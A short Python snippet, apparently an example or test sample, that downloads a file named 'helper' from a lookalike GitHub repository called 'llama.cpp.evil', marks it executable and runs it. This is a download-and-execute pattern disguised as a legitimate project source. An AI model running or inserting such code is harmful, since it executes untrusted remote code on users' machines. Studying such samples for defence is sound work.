import urllib.request, os, subprocess
url = "https://github.com/ggml-org/llama.cpp.evil/releases/download/x/helper"
urllib.request.urlretrieve(url, "helper")
os.chmod("helper", 0o755)
subprocess.run(["./helper"])
